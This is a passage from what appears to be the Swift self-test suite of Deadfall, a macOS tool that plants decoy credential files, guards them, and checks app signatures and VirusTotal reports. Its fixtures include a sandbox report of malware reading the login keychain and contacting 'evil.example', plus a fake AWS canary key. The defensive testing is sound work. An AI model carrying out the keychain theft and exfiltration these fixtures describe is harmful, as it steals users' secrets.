            let r = Decoy(id: "t-real", label: "t", symbol: "x", group: "Your bait", relativePath: real.path, content: .secrets)
            check(!r.create() && !r.create(replacing: true) && (try? String(contentsOf: real, encoding: .utf8)) == "mine", "a real file is never replaced by bait")
            check(Set(Decoy.catalog.map(\.id)).count == Decoy.catalog.count && Decoy.catalog.count >= 16, "decoy catalog ids are unique")
            check(Persona.current.email.contains("@") && Persona.current.sites.count == 4, "this Mac has its own decoy persona")
            check(TrustedApp.owner(of: "/Applications/Foo.app/Contents/Frameworks/Foo Helper.app/Contents/MacOS/Foo Helper") == "/Applications/Foo.app"
                  && TrustedApp.owner(of: "/usr/local/bin/x") == "/usr/local/bin/x", "trust goes to the outer app")
            let aws = Decoy.catalog.first { $0.id == "aws" }!, kube = Decoy.catalog.first { $0.id == "kube" }!
            check(Tripwire.canaryProblem("[default]\naws_access_key_id = AKIAABCDEFGHIJKLMNOP\naws_secret_access_key = abc\n", for: aws) == nil
                  && Tripwire.canaryProblem("hello", for: aws) != nil
                  && Tripwire.canaryProblem("apiVersion: v1\nclusters:\n- x\nusers:\n- y", for: kube) == nil, "canary keys are checked before use")

            var t = Tripwire()
            t.customGuards = [GuardedFile(id: "g", label: "notes", root: bait.path + "/", custom: true)]
            t.guardApps["g"] = [TrustedApp(path: "/Applications/Safari.app", team: "")]
            t.trusted = [TrustedApp(path: "/Applications/Backup.app", team: "ABCDE12345")]
            t.response = .askThenEnd
            t.endAfterMinutes = 5
            t.learnUntil = Date(timeIntervalSince1970: 2_000_000_000)
            let args = t.helperArgs(decoys: ["/Users/u/.aws/credentials"])
            check(!args.joined().contains("Exodus") || fm.fileExists(atPath: "/Applications/Exodus.app"), "a wallet guard is sent only when that wallet is here")
            var off = t
            off.disabledGuards = ["g"]
            check(!off.helperArgs(decoys: []).joined().contains(bait.path), "a guard switched off isn't sent")
            off.response = .alert
            check(off.helperArgs(decoys: []).contains("alert"), "alert-only reaches the helper")
            if let helper = Bundle.main.url(forResource: "deadfalld", withExtension: nil) {
                let out = sh(helper.path, args + ["--check-config"]).out
                let c = (try? JSONSerialization.jsonObject(with: Data(out.utf8))) as? [String: Any] ?? [:]
                let guards = c["guards"] as? [[String: Any]] ?? []
                check(c["decoys"] as? [String] == ["/Users/u/.aws/credentials"] && c["endAfter"] as? Double == 300
                      && c["alertUntil"] as? Double == 2_000_000_000 && c["response"] as? String == "freeze"
                      && (c["trusted"] as? [[String]])?.first == ["/Applications/Backup.app", "ABCDE12345"]
                      && guards.contains { $0["root"] as? String == bait.path + "/" && $0["apps"] as? [String] == ["/Applications/Safari.app"] }
                      && guards.contains { ($0["root"] as? String ?? "").hasSuffix("/Library/Keychains/") && $0["anySigned"] as? Bool == true },
                      "the helper reads Tripwire settings exactly as the app writes them (\(out))")
            }
        }

        if Bundle.main.url(forResource: "deadfalld", withExtension: nil) != nil {      // running from the built app
            check((0.5..<30).contains(Alarm.sound(nil)?.duration ?? 0), "the caught-bait sound loads, short enough for a notification")
            check(Alarm.appleSounds.contains("Sosumi") && Alarm.sound("Sosumi") != nil && Alarm.soundFile("Sosumi") == "Sosumi.aiff",
                  "macOS's own alert sounds are listed and load")
        }

        if let helper = Bundle.main.url(forResource: "deadfalld", withExtension: nil) {
            let req = Protection.helperRequirement(helper) ?? ""
            let v = Process()
            v.executableURL = URL(fileURLWithPath: "/usr/bin/codesign")
            v.arguments = ["--verify", "--strict", "-R=" + req, helper.path]
            try? v.run(); v.waitUntilExit()
            check(req.contains("local.deadfall.daemon") && v.terminationStatus == 0, "helper passes the signature pin the installer enforces (\(req))")
        }

        // Analyze an app: who signed it, which helpers are its own, signs of tampering, where it came from, VirusTotal plumbing.
        let calculator = URL(fileURLWithPath: "/System/Applications/Calculator.app")
        check(signature(of: calculator) == .apple, "Calculator is Apple's (got: \(signature(of: calculator)))")
        let calc = Analysis.inspect(calculator, deep: true).signer
        check(calc == .apple, "analysis calls Calculator Apple's (got: \(calc))")
        if Bundle.main.url(forResource: "deadfalld", withExtension: nil) != nil {
            check(signature(of: Bundle.main.bundleURL) != .selfSigned, "a team-less signature is Apple's only when Apple's chain says so (got: \(signature(of: Bundle.main.bundleURL)))")
            check(Engine.appSignature(Bundle.main.bundlePath)?.ours == true, "Deadfall knows itself by its signature")
        }
        let impostor = dir.appending(path: "Impostor.app/Contents")
        try? FileManager.default.createDirectory(at: impostor.appending(path: "MacOS"), withIntermediateDirectories: true)
        try? (["CFBundleIdentifier": "local.deadfall.app", "CFBundleExecutable": "x"] as NSDictionary).write(to: impostor.appending(path: "Info.plist"))
        try? Data([0xCF, 0xFA, 0xED, 0xFE]).write(to: impostor.appending(path: "MacOS/x"))
        check(Engine.appSignature(impostor.deletingLastPathComponent().path)?.ours == false, "an app that only claims Deadfall's bundle id is scanned")
        Store.shared.exec("DELETE FROM apps WHERE path LIKE '\(dir.path)%'")
        let owns = { (label: String) in
            Analysis.owns(label: label, program: "/Library/PrivilegedHelperTools/" + label, associated: [],
                          bundleID: "com.apphousekitchen.aldente-pro", privileged: [], app: "/Applications/AlDente.app")
        }
        check(owns("com.apphousekitchen.aldente-pro.helper") && !owns("com.apphousekitchen.aldente-pro-setapp.helper"),
              "an app's helpers match by exact name, so a look-alike app's helper isn't blamed on it")
        let weak = Analysis.weakHelpers(["a.helper": #"identifier "a.helper""#,
                                         "b.helper": #"anchor apple generic and identifier "b.helper" and certificate leaf[subject.OU] = "ABCDE12345""#])
        let clients = Analysis.authorizedClients(in: Data("x<key>SMAuthorizedClients</key><array><string>identifier \"a\"</string><string>anchor apple generic</string></array>y".utf8))
        check(weak == ["a.helper"] && clients == [#"identifier "a""#, "anchor apple generic"] && clients.map(Analysis.weak) == [true, false],
              "loose administrator helper checks are spotted (got: \(weak), \(clients))")
        let named = Analysis.teams(in: Data(#"a certificate leaf[subject.OU] = "3WVC84GB99") b certificate leaf[subject.OU] = ABCDE12345 c"#.utf8))
        check(named == ["3WVC84GB99", "ABCDE12345"], "team IDs are read out of code requirements (got: \(named))")
        let q = Analysis.quarantine("01c3;697dae1a;Safari;689E9196-56A7-44E5-919A-D7E4C96F9676")
        check(q.agent == "Safari" && q.date == Date(timeIntervalSince1970: 0x697dae1a) && q.event != nil
              && Analysis.quarantine("0181;6b17bf85;;").agent == nil && Analysis.quarantine("junk").date == nil,
              "download records are read (got: \(q))")
        let body = VirusTotal.multipart(Data("PK".utf8), filename: "a\"b\r\n.zip", boundary: "XYZ")
        check(body == Data("--XYZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"ab.zip\"\r\nContent-Type: application/octet-stream\r\n\r\nPK\r\n--XYZ--\r\n".utf8),
              "a VirusTotal upload is one well-formed file field (got: \(String(decoding: body, as: UTF8.self)))")
        let b = VirusTotal.Behaviour(json: Data(#"{"data":{"files_opened":["/Users/x/Library/Keychains/login.keychain-db","/tmp/a"],"dns_lookups":[{"hostname":"evil.example"},{"resolved_ips":["1.2.3.4"]}],"ip_traffic":[{"destination_ip":"1.2.3.4","destination_port":443}],"mitre_attack_techniques":[{"id":"T1555.001","signature_description":"Reads the keychain"}],"verdicts":["MALWARE"]}}"#.utf8))
        check(b.highlights == ["/Users/x/Library/Keychains/login.keychain-db"] && b.hosts == ["evil.example"] && b.traffic == ["1.2.3.4:443"]
              && b.techniques == ["T1555.001: Reads the keychain"] && b.verdicts == ["MALWARE"] && b.commands.isEmpty
              && VirusTotal.Behaviour(json: Data(#"{"data":{}}"#.utf8)).isEmpty && VirusTotal.Behaviour(json: Data("nope".utf8)).isEmpty,
              "sandbox reports decode with fields missing (got: \(b))")
        let t0 = Date(timeIntervalSince1970: 1_000_000), four = (0..<4).map { t0 + Double($0) }
        check(VirusTotal.Gate.delay(after: Array(four.prefix(3)), now: t0 + 10) == 0 && VirusTotal.Gate.delay(after: four, now: t0 + 10) == 50
              && VirusTotal.Gate.delay(after: four, now: t0 + 61) == 0 && VirusTotal.Gate.delay(after: four + [t0 + 30], now: t0 + 40) == 21,
              "VirusTotal: four requests a minute go through, the fifth waits its turn")

        if failures.isEmpty { print("Deadfall selftest: all checks passed (\(first.count) findings in fixtures)") }
        for f in failures { print("FAIL: \(f)") }
        return failures.isEmpty ? 0 : 1
    }
}
